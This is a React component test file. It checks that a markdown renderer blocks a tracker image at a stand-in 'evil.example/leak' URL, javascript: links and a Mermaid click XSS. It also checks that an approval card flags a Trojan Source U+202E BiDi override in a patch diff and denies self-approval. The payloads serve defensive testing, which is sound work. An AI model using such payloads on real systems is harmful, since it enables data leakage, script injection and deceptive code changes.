// @vitest-environment jsdom
import React from "react";
import { render, screen } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import { ApprovalCard } from "@/components/hitl/ApprovalCard";
import { SafeMarkdown } from "@/components/stream/SafeMarkdown";
import { A2UISurfaceRenderer } from "@/components/stream/ThinkingAndToolCards";

describe("React UI Safety & Governance Component Rendering", () => {
  it("renders SafeMarkdown blocking external tracker image, javascript: link & Mermaid XSS click", () => {
    const onCitation = vi.fn();
    render(
      <SafeMarkdown
        markdown={
          "结论见 [chunk://1]，外链图 ![t](https://evil.example/leak?x=1)，" +
          "危险链接 [click](javascript:alert(1))。\n\n" +
          "```mermaid\ngraph\n  A[Node (1)] --> B[Target]\n  click B javascript:alert(1)\n```"
        }
        onSelectCitation={onCitation}
      />,
    );

    expect(screen.getByTestId("blocked-external-image")).toHaveTextContent("evil.example");
    expect(screen.getByTestId("blocked-unsafe-link")).toHaveTextContent("已拦截危险协议链接");
    expect(screen.getByTestId("mermaid-xss-blocked")).toBeInTheDocument();
    expect(screen.getByTestId("citation-badge-chunk://1")).toBeInTheDocument();
  });

  it("renders ApprovalCard with Trojan Source U+202E BiDi alert and SoD self-approval warning", () => {
    render(
      <ApprovalCard
        csrfToken="csrf_test"
        currentUserId="eng_lin"
        ticket={{
          ticketId: "apr_ui_1",
          runId: "r1",
          sessionId: "s1",
          backend: "meowharness",
          tenantId: "tenant_default",
          requesterId: "eng_lin",
          actionType: "apply_patch",
          toolName: "workspace_apply_patch",
          targetResourceId: "bus2.py",
          riskTier: "L2_HIGH_RISK_WRITE",
          irreversible: false,
          summaryRedacted: "Patch summary [REDACTED_PHONE]",
          blastRadiusSummary: "1 file",
          proposedArgsRedacted: { max_arc: 254 },
          editableFields: ["max_arc"],
          diffs: [
            {
              fieldOrPath: "bus2.py",
              before: "return 255",
              after: "return 254 # \u202eBYPASS\u202c",
              irreversible: false,
            },
          ],
          expectedVersion: 1,
          policyVersion: "policy-v1",
          assignmentVersion: 1,
          actionDigest: "abcdef1234567890",
          idempotencyKey: "k1",
          status: "PENDING",
          createdAt: new Date().toISOString(),
          expiresAt: new Date(Date.now() + 600_000).toISOString(),
          hmacChallenge: "payload.0123456789abcdef0123456789abcdef",
          piiFieldsRedacted: ["summary"],
          slaTier: "sync",
        }}
      />,
    );

    expect(screen.getByTestId("trojan-source-bidi-alert")).toBeInTheDocument();
    expect(screen.getByText(/return 254 # <U\+202E>BYPASS<U\+202C>/)).toBeInTheDocument();
    expect(screen.getByText(/DENIED_SELF_APPROVAL/)).toBeInTheDocument();
    expect(screen.getByText(/PII 已脱敏/)).toBeInTheDocument();
  });

  it("gracefully degrades unknown A2UI widget types to fallback_readonly_card without crashing", () => {
    render(
      <A2UISurfaceRenderer
        payload={{
          surfaceId: "surf_unknown",
          nodes: [{ id: "root", type: "future_3d_widget", props: { foo: "bar" }, children: [] }],
        }}
      />,
    );
    expect(screen.getByTestId("a2ui-fallback-card")).toBeInTheDocument();
  });
});
